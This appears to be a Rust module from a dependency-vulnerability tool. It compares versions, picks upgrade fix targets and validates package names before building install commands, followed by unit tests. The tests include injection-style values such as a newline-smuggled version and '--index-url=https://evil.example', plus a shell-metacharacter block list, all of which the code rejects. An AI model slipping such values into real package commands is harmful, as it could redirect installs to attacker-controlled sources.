//! Lenient version comparison used for "outdated" and fix checks.
//! Not a full SemVer implementation: numeric segments are compared, leading
//! zeros and qualifiers (-rc1, +build) are tolerated.

use std::cmp::Ordering;

fn tokens(v: &str) -> (Vec<String>, String) {
    let v = v.trim().trim_start_matches('v');
    let core = v.split('+').next().unwrap_or("");
    let mut parts = core.splitn(2, '-');
    let nums = parts.next().unwrap_or("");
    let pre = parts.next().unwrap_or("").to_string();
    let out: Vec<String> = nums.split('.').map(|p| {
        let digits: String = p.chars().take_while(|c| c.is_ascii_digit()).collect();
        if digits.is_empty() { "0".to_string() } else { digits }
    }).collect();
    (out, pre)
}

/// Compare decimal identifiers without a fixed-width integer conversion.
/// SemVer numeric identifiers are not limited to `u64`; leading zeroes are
/// ignored here only for the lenient comparison entry point. Strict parsers
/// reject them before reaching this function.
fn compare_numeric(a: &str, b: &str) -> Ordering {
    let a = a.trim_start_matches('0');
    let b = b.trim_start_matches('0');
    let a = if a.is_empty() { "0" } else { a };
    let b = if b.is_empty() { "0" } else { b };
    a.len().cmp(&b.len()).then_with(|| a.cmp(b))
}

/// SemVer prerelease precedence: numeric identifiers compare numerically,
/// numeric identifiers sort before non-numeric ones, and a shorter identifier
/// list sorts first when all preceding identifiers are equal.
fn compare_prerelease(a: &str, b: &str) -> Ordering {
    let a_ids: Vec<&str> = a.split('.').collect();
    let b_ids: Vec<&str> = b.split('.').collect();
    for (a, b) in a_ids.iter().zip(b_ids.iter()) {
        let a_numeric = !a.is_empty() && a.chars().all(|c| c.is_ascii_digit());
        let b_numeric = !b.is_empty() && b.chars().all(|c| c.is_ascii_digit());
        let ordering = match (a_numeric, b_numeric) {
            (true, true) => compare_numeric(a, b),
            (true, false) => Ordering::Less,
            (false, true) => Ordering::Greater,
            (false, false) => a.cmp(b),
        };
        if ordering != Ordering::Equal { return ordering; }
    }
    a_ids.len().cmp(&b_ids.len())
}

pub fn compare(a: &str, b: &str) -> Ordering {
    let (na, pa) = tokens(a);
    let (nb, pb) = tokens(b);
    let n = na.len().max(nb.len());
    for i in 0..n {
        let x = na.get(i).map(String::as_str).unwrap_or("0");
        let y = nb.get(i).map(String::as_str).unwrap_or("0");
        let c = compare_numeric(x, y);
        if c != Ordering::Equal { return c; }
    }
    // equal numeric parts: a release sorts after a pre-release of the same version
    match (pa.is_empty(), pb.is_empty()) {
        (true, true) => Ordering::Equal,
        (true, false) => Ordering::Greater,
        (false, true) => Ordering::Less,
        (false, false) => compare_prerelease(&pa, &pb),
    }
}

/// Compare only values accepted by the conservative installed-version parser.
/// `None` means that no version ordering can be established; callers must not
/// turn that unknown result into either equality or inequality.
pub(crate) fn compare_version_like(a: &str, b: &str) -> Option<Ordering> {
    if !is_version_like(a) || !is_version_like(b) { return None; }
    Some(compare(a, b))
}

pub fn same_version(a: &str, b: &str) -> bool {
    // Do not strip arbitrary characters: doing so would turn malformed values
    // such as `1.0.0junk` into an apparently valid `1.0.0` comparison.
    compare_version_like(a.trim(), b.trim()) == Some(Ordering::Equal)
}

pub fn is_older(current: &str, latest: &str) -> bool {
    compare(current, latest) == Ordering::Less
}

/// True if `installed` satisfies ">= fixed" (i.e. the fix is present).
pub fn at_least(installed: &str, fixed: &str) -> bool {
    if fixed == "*" || fixed.is_empty() { return false; }
    compare(installed, fixed) != Ordering::Less
}

/// Whether `id` is a valid dot-separated identifier for pre-release/build
/// metadata: non-empty and only `[0-9A-Za-z-]`.
fn semver_ident_chars_ok(id: &str) -> bool {
    !id.is_empty() && id.chars().all(|c| c.is_ascii_alphanumeric() || c == '-')
}

/// Prerelease identifiers additionally follow the SemVer leading-zero rule for
/// purely numeric identifiers. Build metadata deliberately does not: numeric
/// build identifiers such as `01` are valid SemVer.
fn semver_prerelease_ident_ok(id: &str) -> bool {
    semver_ident_chars_ok(id)
        && !(id.len() > 1 && id.starts_with('0') && id.chars().all(|c| c.is_ascii_digit()))
}

fn semver_build_ident_ok(id: &str) -> bool {
    semver_ident_chars_ok(id)
}

/// Strict SemVer check for fix targets: a numeric `MAJOR.MINOR.PATCH` core
/// with optional `-prerelease` and `+build`, plus the go-style leading `v`.
/// Surrounding whitespace and line breaks are rejected here rather than being
/// silently normalized: external advisory values must reach a fixer only in
/// their exact, validated form. Free strings, ranges, shell text and option-
/// like values are rejected — a version that reaches a fixer can contain nothing
/// but a version.
pub fn is_semver(v: &str) -> bool {
    if v != v.trim() || v.contains(['\n', '\r']) { return false; }
    // tolerate one leading "v" when a digit follows (v1.2.3)
    let v = match v.strip_prefix('v') {
        Some(rest) if rest.as_bytes().first().is_some_and(|c| c.is_ascii_digit()) => rest,
        _ => v,
    };
    let core_pre = v.split_once('+').map(|(c, _)| c).unwrap_or(v);
    if let Some((_, build)) = v.split_once('+') {
        if !build.split('.').all(semver_build_ident_ok) { return false; }
    }
    let (core, pre) = match core_pre.split_once('-') {
        Some((c, p)) => (c, Some(p)),
        None => (core_pre, None),
    };
    if core.is_empty() || core.split('.').count() != 3 || !core.split('.').all(|p| {
        !p.is_empty() && p.chars().all(|c| c.is_ascii_digit()) && (p == "0" || !p.starts_with('0'))
    }) {
        return false;
    }
    match pre {
        None => true,
        Some(pre) => !pre.is_empty() && pre.split('.').all(semver_prerelease_ident_ok),
    }
}

/// RubyGems advisory fix versions legitimately carry four numeric segments
/// (`3.0.1.1` — the official Ruby advisory for CVE-2024-27280 recommends
/// `stringio 3.0.1.1`); the ecosystem string varies by scanner ("gem", "ruby",
/// "rubygems"). Every other ecosystem keeps strict three-part SemVer.
fn is_rubygems_ecosystem(ecosystem: &str) -> bool {
    matches!(ecosystem, "gem" | "ruby" | "rubygems")
}

/// A RubyGems fix candidate: three or four dot-separated pure-numeric segments,
/// each following the strict SemVer per-segment rule (non-empty, ASCII digits,
/// no leading zero unless the segment is exactly `0`). Whitespace, newlines,
/// ranges, free strings and 5+ segments stay rejected so a malformed advisory
/// value still fails closed.
fn is_rubygems_fix_version(v: &str) -> bool {
    if v != v.trim() || v.contains(['\n', '\r']) { return false; }
    let parts: Vec<&str> = v.split('.').collect();
    if parts.len() != 3 && parts.len() != 4 { return false; }
    parts.iter().all(|p| {
        !p.is_empty() && p.chars().all(|c| c.is_ascii_digit()) && (*p == "0" || !p.starts_with('0'))
    })
}

/// Whether `v` is an acceptable fix-version candidate for `ecosystem`. Strict
/// SemVer everywhere; RubyGems additionally accepts four-segment numeric
/// versions (`3.0.1.1`). Malformed, ranged or free-text values fail closed.
pub fn is_fix_version(ecosystem: &str, v: &str) -> bool {
    is_semver(v) || (is_rubygems_ecosystem(ecosystem) && is_rubygems_fix_version(v))
}

/// Normalize an accepted fix target for its ecosystem before it reaches a
/// fixer or a package-manager command. The input remains strict SemVer (with
/// at most one optional leading `v`); surrounding whitespace and all other
/// decorations are rejected by `is_semver`.
///
/// Go module versions use exactly one leading `v`. Composer's semantic
/// version is kept bare here; `fix_composer_lock` then preserves whether the
/// existing lockfile entry uses a `v` prefix, so an input such as `v1.2.3`
/// can never become `vv1.2.3`. Other ecosystems use the bare canonical form.
pub fn normalize_fix_target(ecosystem: &str, target: &str) -> Result<String, String> {
    if !is_semver(target) {
        return Err("invalid fix target: expected a strict semantic version".into());
    }
    let bare = target.strip_prefix('v').unwrap_or(target);
    Ok(match ecosystem {
        "go" => format!("v{bare}"),
        _ => bare.to_string(),
    })
}

/// Validate a target at every fix entry point. An explicit target must be a
/// real upgrade over a known, version-like installed version; an equal version
/// is a no-op and a downgrade is never allowed. Missing or malformed installed
/// versions are rejected rather than treated as version zero. The error
/// deliberately does not interpolate the untrusted target, so a
/// multiline advisory value cannot inject terminal or database-log lines.
pub fn validate_fix_target(target: &str, installed: Option<&str>) -> Result<(), String> {
    if !is_semver(target) {
        return Err("Invalid fix target: expected a strict semantic version such as 4.17.21.".into());
    }
    let installed = installed.filter(|v| !v.is_empty()).ok_or_else(|| {
        "Refusing fix target: the installed version is unknown or malformed.".to_string()
    })?;
    if !is_version_like(installed) {
        return Err("Refusing fix target: the installed version is unknown or malformed.".into());
    }
    match compare(target, installed) {
        std::cmp::Ordering::Greater => {}
        std::cmp::Ordering::Equal => return Err("Refusing fix target: the installed version already satisfies it.".into()),
        std::cmp::Ordering::Less => return Err("Refusing downgrade: the target is older than the installed version.".into()),
    }
    Ok(())
}

/// The smallest fix version above the installed one — the upgrade target.
/// Finding-level fix versions (scanner view) and the CVE's branch list are
/// one candidate set; versions at or below the installed one are not
/// applicable (S18).
///
/// Shared by the explanation engine (`exposure::explain`) and the
/// `component fix` preview (CLI + API, B9). Moved here from exposure.rs so
/// every fix-target selection reuses this one implementation instead of
/// duplicating it (B9).
pub fn pick_applicable_fix(installed: Option<&str>, finding_fixes: &[String], cve_fixes: &[String]) -> Option<String> {
    let installed = installed?;
    if installed.is_empty() || !is_version_like(installed) { return None; }
    let mut candidates: Vec<&str> = finding_fixes.iter().chain(cve_fixes.iter()).map(|s| s.as_str())
        .filter(|f| is_semver(f) && compare(installed, f) == std::cmp::Ordering::Less)
        .collect();
    candidates.sort_by(|a, b| compare(a, b));
    candidates.dedup();
    candidates.first().map(|f| (*f).to_string())
}

/// Component-level fix target for the `component fix` preview (B9): for each
/// finding, `pick_applicable_fix` yields the smallest fix version above the
/// installed one (explanation-engine logic); the component target is the
/// HIGHEST of those per-finding fixes — the smallest single upgrade that
/// covers EVERY finding on the component.
///
/// A union-min over all candidates (the old selection) picks one stale
/// branch fix instead: vite 5.4.21 with per-CVE fixes 6.4.2/6.4.3/6.4.4/6.4.6
/// targeted 6.4.2 and left the other findings open.
///
/// `per_finding` carries one (finding fix_versions, cve fix_versions) pair
/// per finding — see `findings::fix_candidates`. `None` = no finding has an
/// applicable fix above the installed version (all findings are already
/// satisfied or carry no usable fix).
pub fn component_fix_target(installed: &str, per_finding: &[(Vec<String>, Vec<String>)]) -> Option<String> {
    let mut covers: Vec<String> = per_finding.iter()
        .filter_map(|(finding_fixes, cve_fixes)| pick_applicable_fix(Some(installed), finding_fixes, cve_fixes))
        .collect();
    covers.sort_by(|a, b| compare(a, b));
    covers.dedup();
    covers.pop()
}

/// Installed versions may use a shorter numeric core than SemVer (for example
/// `1.2` or `v1.2`), but trailing junk, non-numeric segments, whitespace and
/// malformed pre-release/build metadata are unknown rather than version zero.
/// This guard is used only where a conservative version verdict is required.
pub(crate) fn is_version_like(value: &str) -> bool {
    if value.is_empty() || value != value.trim() || value.contains(['\n', '\r']) {
        return false;
    }
    let value = match value.strip_prefix('v') {
        Some(rest) if rest.as_bytes().first().is_some_and(|c| c.is_ascii_digit()) => rest,
        _ => value,
    };
    let core_pre = value.split_once('+').map(|(core, _)| core).unwrap_or(value);
    if let Some((_, build)) = value.split_once('+') {
        if !build.split('.').all(semver_build_ident_ok) {
            return false;
        }
    }
    let (core, pre) = match core_pre.split_once('-') {
        Some((core, pre)) => (core, Some(pre)),
        None => (core_pre, None),
    };
    let core_parts: Vec<&str> = core.split('.').collect();
    if core.is_empty()
        || core_parts.len() > 5
        || !core_parts.iter().all(|part| {
            !part.is_empty()
                && part.chars().all(|c| c.is_ascii_digit())
                && (*part == "0" || !part.starts_with('0'))
        })
    {
        return false;
    }
    match pre {
        None => true,
        Some(pre) => !pre.is_empty() && pre.split('.').all(semver_prerelease_ident_ok),
    }
}

/// Result of the conservative fix-target evaluation. Keeping the distinction
/// between a known negative and an unknown/ambiguous candidate set is necessary
/// for nullable API fields such as `fix_available`.
#[derive(Debug, Clone, PartialEq, Eq)]
pub(crate) enum FixTargetEvaluation {
    Target(String),
    NoApplicableFix,
    Unknown,
}

/// Evaluate all finding/CVE candidate pairs without silently dropping malformed
/// values. A finding with no usable candidate and without a satisfied installed
/// version makes the result unknown; this also covers empty and placeholder-only
/// fix lists. The public `Option<String>` wrapper below deliberately collapses
/// the two non-target states for callers that only need a target.
pub(crate) fn evaluate_conservative_fix_target(
    installed: Option<&str>,
    per_finding: &[(Vec<String>, Vec<String>)],
) -> FixTargetEvaluation {
    let Some(installed) = installed.filter(|v| !v.is_empty()) else {
        return FixTargetEvaluation::Unknown;
    };
    if !is_version_like(installed) || per_finding.is_empty() {
        return FixTargetEvaluation::Unknown;
    }
    for (finding_fixes, cve_fixes) in per_finding {
        let mut satisfied = false;
        for raw in finding_fixes.iter().chain(cve_fixes.iter()) {
            if raw.trim().is_empty() || raw.trim() == "*" {
                continue;
            }
            // A free-text or otherwise malformed candidate is ambiguous,
            // never something to silently discard in favor of another value.
            if !is_semver(raw) {
                return FixTargetEvaluation::Unknown;
            }
            if compare_version_like(installed, raw).is_some_and(|ordering| ordering != Ordering::Less) {
                satisfied = true;
            }
        }
        let applicable = pick_applicable_fix(Some(installed), finding_fixes, cve_fixes);
        if applicable.is_none() && !satisfied {
            return FixTargetEvaluation::Unknown;
        }
        if let Some(target) = applicable.as_deref() {
            // `pick_applicable_fix` deliberately chooses the smallest valid
            // branch. Equivalent spellings of that same version are not a
            // reason to depend on input order, however.
            let ambiguous_equivalent = finding_fixes.iter().chain(cve_fixes.iter()).any(|raw| {
                is_semver(raw)
                    && compare(installed, raw) == Ordering::Less
                    && compare(raw, target) == Ordering::Equal
                    && raw.as_str() != target
            });
            if ambiguous_equivalent {
                return FixTargetEvaluation::Unknown;
            }
        }
    }
    match component_fix_target(installed, per_finding) {
        Some(target) => FixTargetEvaluation::Target(target),
        None => FixTargetEvaluation::NoApplicableFix,
    }
}

/// Conservative component target for API context. Valid candidates use the
/// exact `pick_applicable_fix`/`component_fix_target` rule above. Unlike that
/// legacy helper, this variant never silently discards a finding with unknown
/// or malformed candidates: if a finding has no applicable fix and is not
/// already satisfied by the installed version, the component target is
/// unknown (`None`). Already satisfied findings remain harmless to ignore.
pub fn component_fix_target_conservative(
    installed: Option<&str>,
    per_finding: &[(Vec<String>, Vec<String>)],
) -> Option<String> {
    match evaluate_conservative_fix_target(installed, per_finding) {
        FixTargetEvaluation::Target(target) => Some(target),
        FixTargetEvaluation::NoApplicableFix | FixTargetEvaluation::Unknown => None,
    }
}

/// Strict version flags for the API remediation contract, shared with
/// `findings::derive_version_flags`. It returns `None` (unknown) whenever any
/// fix version is not acceptable for the component's ecosystem or the installed
/// version is not version-like. Unknown/ambiguity must surface as `null`, never
/// as a false `Some(true)`/`Some(false)`. Fix candidates are validated with
/// `is_fix_version`, so RubyGems four-segment versions (`3.0.1.1`) are accepted
/// while every other ecosystem keeps strict three-part SemVer.
pub fn derive_version_flags_strict(
    ecosystem: &str,
    installed: Option<&str>,
    fix_versions: &[String],
) -> (Option<bool>, Option<bool>) {
    let Some(installed) = installed.filter(|v| !v.is_empty()) else {
        return (None, None);
    };
    if !is_version_like(installed) {
        return (None, None);
    }
    let fixes: Vec<&str> = fix_versions
        .iter()
        .map(|s| s.as_str())
        .filter(|s| {
            let placeholder = s.trim();
            !placeholder.is_empty() && placeholder != "*"
        })
        .collect();
    if fixes.is_empty() {
        return (None, None);
    }
    // A malformed fix version makes the candidate set ambiguous: unknown.
    if fixes.iter().any(|f| !is_fix_version(ecosystem, f)) {
        return (None, None);
    }
    let satisfies = fixes.iter().any(|fix| {
        compare_version_like(installed, fix).is_some_and(|ordering| ordering != Ordering::Less)
    });
    (Some(!satisfies), Some(satisfies))
}

/// Conservative component-name syntax shared by every lockfile fixer. The
/// supported ecosystems use ASCII package identifiers with optional scope,
/// path and Maven `group:artifact` separators. Control characters, whitespace,
/// quotes and markup/shell delimiters are rejected before any file is read or
/// written; this is intentionally stricter than a display-only name check.
pub fn is_safe_fix_component_name(name: &str) -> bool {
    !name.is_empty()
        && name.len() <= 214
        && name.chars().all(|c| {
            c.is_ascii_alphanumeric() || matches!(c, '-' | '_' | '.' | '/' | '@' | ':')
        })
}

/// Validate a package name before it is interpolated into a copyable
/// package-manager command. Component names originate from scanner/SBOM
/// data and are untrusted: shell metacharacters (`;`, `&`, `|`, backtick,
/// `$`, quotes, whitespace, glob characters, …) must never reach a command
/// line. Returns the name unchanged when it is safe for the ecosystem,
/// `None` otherwise (caller must then omit or reject the command).
pub fn validate_package_name_for_command(ecosystem: &str, name: &str) -> Option<String> {
    if name.is_empty() || name.len() > 214 {
        return None;
    }
    // Hard reject: shell metacharacters, whitespace, glob characters.
    const FORBIDDEN: &[char] = &[
        ';', '&', '|', '`', '$', '(', ')', '<', '>', '^', '#', '!', '*', '?', '[', ']', '{', '}',
        '\\', '\'', '"', ' ', '\t', '\n', '\r', '~',
    ];
    if name.chars().any(|c| FORBIDDEN.contains(&c)) {
        return None;
    }
    match ecosystem {
        "npm" => {
            // npm: lowercase alphanumerics plus @scope/ package separators.
            if !name
                .chars()
                .all(|c| c.is_ascii_alphanumeric() || matches!(c, '-' | '_' | '.' | '@' | '/'))
            {
                return None;
            }
        }
        "pypi" | "python" | "pip" => {
            // PyPI: alphanumerics plus - _ .
            if !name
                .chars()
                .all(|c| c.is_ascii_alphanumeric() || matches!(c, '-' | '_' | '.'))
            {
                return None;
            }
        }
        "cargo" | "rust" => {
            // Cargo: alphanumerics plus - _
            if !name
                .chars()
                .all(|c| c.is_ascii_alphanumeric() || matches!(c, '-' | '_'))
            {
                return None;
            }
        }
        "go" => {
            // Go module paths: alphanumerics plus / - _ . (no ~ — already
            // rejected above as a shell metacharacter).
            if !name
                .chars()
                .all(|c| c.is_ascii_alphanumeric() || matches!(c, '/' | '-' | '_' | '.'))
            {
                return None;
            }
        }
        _ => {
            // Unknown ecosystem: conservative allowlist.
            if !name
                .chars()
                .all(|c| c.is_ascii_alphanumeric() || matches!(c, '-' | '_' | '.' | '/'))
            {
                return None;
            }
        }
    }
    Some(name.to_string())
}

/// Build a copyable package-manager upgrade command for a component. Both
/// the package name and the target version are validated before
/// interpolation; `None` means the command must not be offered (the name
/// contains characters that could inject shell syntax).
pub fn build_package_manager_command(
    ecosystem: &str,
    name: &str,
    version: &str,
) -> Option<String> {
    let name = validate_package_name_for_command(ecosystem, name)?;
    if !is_semver(version) {
        return None;
    }
    let v = version.strip_prefix('v').unwrap_or(version);
    Some(match ecosystem {
        "npm" => format!("npm install {name}@{v}"),
        "pypi" | "python" | "pip" => format!("pip install '{name}>={v}'"),
        "cargo" | "rust" => format!("cargo update -p {name} --precise {v}"),
        "go" => format!("go get {name}@v{v}"),
        _ => return None,
    })
}

/// Build a copyable "update manually" hint for when no recorded fix version
/// applies. The package name is validated; the version placeholder is a
/// fixed safe string per ecosystem.
pub fn build_manual_update_hint(ecosystem: &str, name: &str) -> Option<String> {
    let name = validate_package_name_for_command(ecosystem, name)?;
    Some(match ecosystem {
        "npm" => format!("npm install {name}@latest"),
        "pypi" | "python" | "pip" => format!("pip install --upgrade {name}"),
        "cargo" | "rust" => format!("cargo update -p {name}"),
        "go" => format!("go get -u {name}"),
        _ => return None,
    })
}

#[cfg(test)]
mod tests {
    use super::*;
    #[test]
    fn compares() {
        assert!(is_older("1.2.3", "1.10.0"));
        assert!(!is_older("2.0.0", "1.9.9"));
        assert!(at_least("4.17.21", "4.17.21"));
        assert!(!at_least("4.17.20", "4.17.21"));
        assert!(same_version("1.0", "1.0.0"));
        assert!(is_older("1.0.0-rc1", "1.0.0"));
    }

    #[test]
    fn prerelease_identifiers_follow_semver_precedence() {
        assert_eq!(compare("1.0.0-alpha.10", "1.0.0-alpha.2"), Ordering::Greater);
        assert!(at_least("1.0.0-alpha.10", "1.0.0-alpha.2"));
        assert!(!at_least("1.0.0-alpha.2", "1.0.0-alpha.10"));
        assert!(compare("1.0.0-alpha.1", "1.0.0-alpha.beta") == Ordering::Less);
        assert!(compare("1.0.0-alpha.beta", "1.0.0-beta") == Ordering::Less);
        assert!(compare("1.0.0-beta.2", "1.0.0-beta.11") == Ordering::Less);
        assert!(compare("1.0.0-rc.1", "1.0.0") == Ordering::Less);

        let fixes = vec!["1.0.0-alpha.2".to_string()];
        assert_eq!(pick_applicable_fix(Some("1.0.0-alpha.10"), &fixes, &[]), None, "a downgrade is not an applicable fix");
        assert!(validate_fix_target("1.0.0-alpha.2", Some("1.0.0-alpha.10")).is_err());
        assert_eq!(
            derive_version_flags_strict("npm", Some("1.0.0-alpha.10"), &fixes),
            (Some(false), Some(true)),
            "the newer numeric prerelease identifier satisfies the fix"
        );
    }

    #[test]
    fn fix_targets_reject_unknown_installed_versions() {
        let fixes = vec!["0.0.1".to_string()];
        for installed in ["latest", "1.0.0junk", "not-a-version", " 1.0.0 ", "1.0.0 "] {
            assert!(
                validate_fix_target("0.0.1", Some(installed)).is_err(),
                "unknown installed version {installed:?} must reject the target"
            );
            assert_eq!(
                pick_applicable_fix(Some(installed), &fixes, &[]),
                None,
                "unknown installed version {installed:?} must not produce a fix target"
            );
        }
        // Four-part versions are valid (Java/Maven, CalVer, etc.)
        assert!(validate_fix_target("2.0.0", Some("1.0.0.0")).is_ok());
        assert!(validate_fix_target("1.0.1", None).is_err());
        assert!(validate_fix_target("1.0.1", Some("")).is_err());
        // Four-part installed versions now produce flags
        assert_eq!(
            derive_version_flags_strict("npm", Some("1.0.0.0"), &["2.0.0".to_string()]),
            (Some(true), Some(false))
        );
        assert!(validate_fix_target("1.0.1", Some("1.0.0")).is_ok());
    }

    #[test]
    fn strict_flags_accept_numeric_build_zeroes_but_reject_prerelease_zeroes() {
        assert_eq!(
            derive_version_flags_strict("npm", Some("1.2.3"), &["1.2.3+build.01".to_string()]),
            (Some(false), Some(true)),
        );
        assert_eq!(
            derive_version_flags_strict("npm", Some("1.2.3"), &["1.2.3-alpha.01".to_string()]),
            (None, None),
        );
        assert_eq!(
            derive_version_flags_strict("npm", Some(" 1.2.3 "), &["1.2.4".to_string()]),
            (None, None),
        );
    }

    /// M-02: client-supplied fix versions must parse as semantic versions
    /// before they are honored — free strings must never reach a lockfile.
    /// (Audit sample "0.0.0-not-from-advisory" IS valid semver — hyphenated
    /// pre-release identifiers are legal — and is caught one layer later by
    /// the upgrade check, which refuses it against any real installed version.)
    #[test]
    fn is_semver_accepts_versions_and_rejects_free_strings() {
        for ok in ["1.2.3", "0.0.1", "4.17.21", "v4.17.21", "1.2.3-rc.1", "1.2.3+build.5", "1.2.3+build.01", "1.2.3-alpha+build.01", "1.0.0-alpha-beta", "0.0.0-not-from-advisory"] {
            assert!(is_semver(ok), "{ok} must parse as a semantic version");
        }
        for bad in ["", "  ", "latest", "next", "not-a-version", "1..2", "1.2", "4", "1.2.x", "1.2.3-", "01.2.3", "1.2.3-01", "1.2.3-alpha.01", "1.2.3+", "1.2.3+a b", "abc123", "*", "1.2.3.4.5", "^1.2.3", ">=1.2.3", "1.2.3 evil", "1.2.3\ninjected==1", "--index-url=https://evil.example"] {
            assert!(!is_semver(bad), "{bad:?} must NOT parse as a semantic version");
        }
    }

    #[test]
    fn fix_targets_are_normalized_for_the_ecosystem() {
        assert_eq!(normalize_fix_target("go", "1.2.3").unwrap(), "v1.2.3");
        assert_eq!(normalize_fix_target("go", "v1.2.3").unwrap(), "v1.2.3");
        assert_eq!(normalize_fix_target("composer", "1.2.3").unwrap(), "1.2.3");
        assert_eq!(normalize_fix_target("composer", "v1.2.3").unwrap(), "1.2.3");
        assert_eq!(normalize_fix_target("npm", "v1.2.3").unwrap(), "1.2.3");
        assert!(normalize_fix_target("go", "vv1.2.3").is_err());
        assert!(normalize_fix_target("go", "1.2.3\ninjected").is_err());
    }

    /// B9: the applicable fix is the smallest candidate above the installed
    /// version; "*" placeholders and empty strings never apply.
    #[test]
    fn pick_applicable_fix_takes_smallest_above_installed() {
        let fixes = |v: &[&str]| -> Vec<String> { v.iter().map(|s| s.to_string()).collect() };
        let f = fixes(&["8.0.5", "7.3.2", "6.4.2"]);
        assert_eq!(pick_applicable_fix(Some("5.4.21"), &f, &[]).as_deref(), Some("6.4.2"));
        assert_eq!(pick_applicable_fix(Some("6.4.2"), &f, &[]).as_deref(), Some("7.3.2"));
        assert_eq!(pick_applicable_fix(Some("8.0.5"), &f, &[]), None, "installed above every fix: none applicable");
        // candidates may be split across finding and CVE branch lists
        assert_eq!(pick_applicable_fix(Some("5.4.21"), &fixes(&["6.4.6"]), &fixes(&["7.3.8", "6.4.6", "1.5.1"])).as_deref(), Some("6.4.6"));
        // no installed version recorded: nothing is applicable (caller decides)
        assert_eq!(pick_applicable_fix(None, &f, &[]), None);
        // "*" and blank entries are never proposed
        assert_eq!(pick_applicable_fix(Some("1.0.0"), &fixes(&["*", " "]), &[]), None);
    }

    /// B9 regression shape (vite 5.4.21): per-CVE fixes 6.4.2/6.4.3/6.4.4/6.4.6
    /// plus 7.x/8.x branch lists — the component target must be 6.4.6 (the
    /// smallest upgrade covering EVERY finding), never the stale 6.4.2.
    #[test]
    fn component_fix_target_covers_every_finding() {
        let fixes = |v: &[&str]| -> Vec<String> { v.iter().map(|s| s.to_string()).collect() };
        let per_finding = vec![
            (fixes(&["6.4.2"]), fixes(&["8.0.5", "7.3.2", "6.4.2"])),          // CVE-2026-39365 (stale 6.4.2)
            (fixes(&["6.4.4"]), fixes(&["2.14.2", "8.3.3", "7.3.7", "6.4.4", "1.1.0"])),
            (fixes(&["6.4.3"]), fixes(&["8.0.16", "7.3.5", "6.4.3", "0.1.24"])),
            (fixes(&["6.4.6"]), fixes(&["8.3.7", "8.2.5", "7.3.8", "6.4.6", "1.5.1"])),
        ];
        assert_eq!(component_fix_target("5.4.21", &per_finding).as_deref(), Some("6.4.6"));
        // single finding behaves exactly like pick_applicable_fix
        let one = vec![(fixes(&["6.4.2"]), fixes(&["8.0.5", "6.4.2"]))];
        assert_eq!(component_fix_target("5.4.21", &one).as_deref(), Some("6.4.2"));
        // every finding already satisfied by the installed version: no target
        let sat = vec![(fixes(&["6.4.2"]), fixes(&["6.4.2"]))];
        assert_eq!(component_fix_target("6.4.6", &sat), None);
        assert_eq!(component_fix_target("5.4.21", &[]), None);
    }

    /// The conservative context wrapper rejects unknown/malformed candidate
    /// sets instead of silently dropping them, while still allowing findings
    /// whose installed version already satisfies a recorded fix.
    #[test]
    fn conservative_component_target_rejects_unknown_and_invalid_candidates() {
        let fixes = |v: &[&str]| -> Vec<String> { v.iter().map(|s| s.to_string()).collect() };
        let valid = vec![(fixes(&["6.4.2"]), fixes(&["8.0.5", "6.4.2"]))];
        assert_eq!(component_fix_target_conservative(Some("5.4.21"), &valid).as_deref(), Some("6.4.2"));
        assert_eq!(component_fix_target_conservative(None, &valid), None);
        assert_eq!(component_fix_target_conservative(Some(""), &valid), None);
        assert_eq!(component_fix_target_conservative(Some("unknown"), &valid), None);
        assert_eq!(component_fix_target_conservative(Some("latest"), &valid), None);
        assert_eq!(component_fix_target_conservative(Some("5.4.21"), &[(vec![], vec![])]), None);
        assert_eq!(
            component_fix_target_conservative(Some("5.4.21"), &[(fixes(&["latest"]), fixes(&["6.4.2"]))]),
            None,
            "a malformed candidate makes the candidate set ambiguous"
        );
        assert_eq!(
            component_fix_target_conservative(Some("5.4.21"), &[(fixes(&["6.4.2"]), fixes(&["v6.4.2"]))]),
            None,
            "equivalent spellings of one target are ambiguous rather than order-dependent"
        );
        let mut unknown_sibling = valid.clone();
        unknown_sibling.push((vec![], vec![]));
        assert_eq!(component_fix_target_conservative(Some("5.4.21"), &unknown_sibling), None);

        let satisfied_and_applicable = vec![
            (fixes(&["6.4.2"]), fixes(&[])), // installed 6.4.6 already satisfies this finding
            (fixes(&["6.4.8"]), fixes(&[])),
        ];
        assert_eq!(component_fix_target_conservative(Some("6.4.6"), &satisfied_and_applicable).as_deref(), Some("6.4.8"));
    }

    /// Strict version flags: a free-text fix value such as `latest` or a
    /// malformed segment must yield `None` (unknown), never `Some(true)`.
    #[test]
    fn strict_version_flags_reject_malformed_fix_versions() {
        let fixes = |v: &[&str]| -> Vec<String> { v.iter().map(|s| s.to_string()).collect() };
        // Valid semver fixes behave like the lenient derivation.
        assert_eq!(
            derive_version_flags_strict("npm", Some("1.3.0"), &fixes(&["1.3.17"])),
            (Some(true), Some(false)),
            "installed 1.3.0 < fix 1.3.17 → affected, not satisfied"
        );
        assert_eq!(
            derive_version_flags_strict("npm", Some("1.3.17"), &fixes(&["1.3.17"])),
            (Some(false), Some(true)),
            "installed 1.3.17 >= fix 1.3.17 → not affected, satisfied"
        );
        // `latest` is not a version: unknown, never "satisfied".
        assert_eq!(
            derive_version_flags_strict("npm", Some("1.3.0"), &fixes(&["latest"])),
            (None, None),
            "latest must yield null, not Some(true)"
        );
        // Trailing junk: unknown.
        assert_eq!(
            derive_version_flags_strict("npm", Some("1.3.0"), &fixes(&["1.3.17\ninjected==1"])),
            (None, None)
        );
        // Non-numeric segments: unknown.
        assert_eq!(
            derive_version_flags_strict("npm", Some("1.3.0"), &fixes(&["1.3.x"])),
            (None, None)
        );
        // Mixed valid + malformed: the whole set is ambiguous → unknown.
        assert_eq!(
            derive_version_flags_strict("npm", Some("1.3.0"), &fixes(&["1.3.17", "latest"])),
            (None, None)
        );
        // No installed version or no fixes: unknown.
        assert_eq!(derive_version_flags_strict("npm", None, &fixes(&["1.3.17"])), (None, None));
        assert_eq!(derive_version_flags_strict("npm", Some(""), &fixes(&["1.3.17"])), (None, None));
        assert_eq!(derive_version_flags_strict("npm", Some("1.3.0"), &fixes(&[])), (None, None));
        assert_eq!(derive_version_flags_strict("npm", Some("1.3.0"), &fixes(&["*"])), (None, None));
        // Non-version-like installed version: unknown.
        assert_eq!(derive_version_flags_strict("npm", Some("unknown"), &fixes(&["1.3.17"])), (None, None));
        assert_eq!(derive_version_flags_strict("npm", Some("latest"), &fixes(&["1.3.17"])), (None, None));
    }

    /// Issue #16: a RubyGems finding whose advisory fix version has four numeric
    /// components (`3.0.1.1`) must satisfy strict verification once the installed
    /// version is newer (`3.1.1`), while malformed/ambiguous candidates still fail
    /// closed and non-RubyGems ecosystems keep strict three-part SemVer.
    #[test]
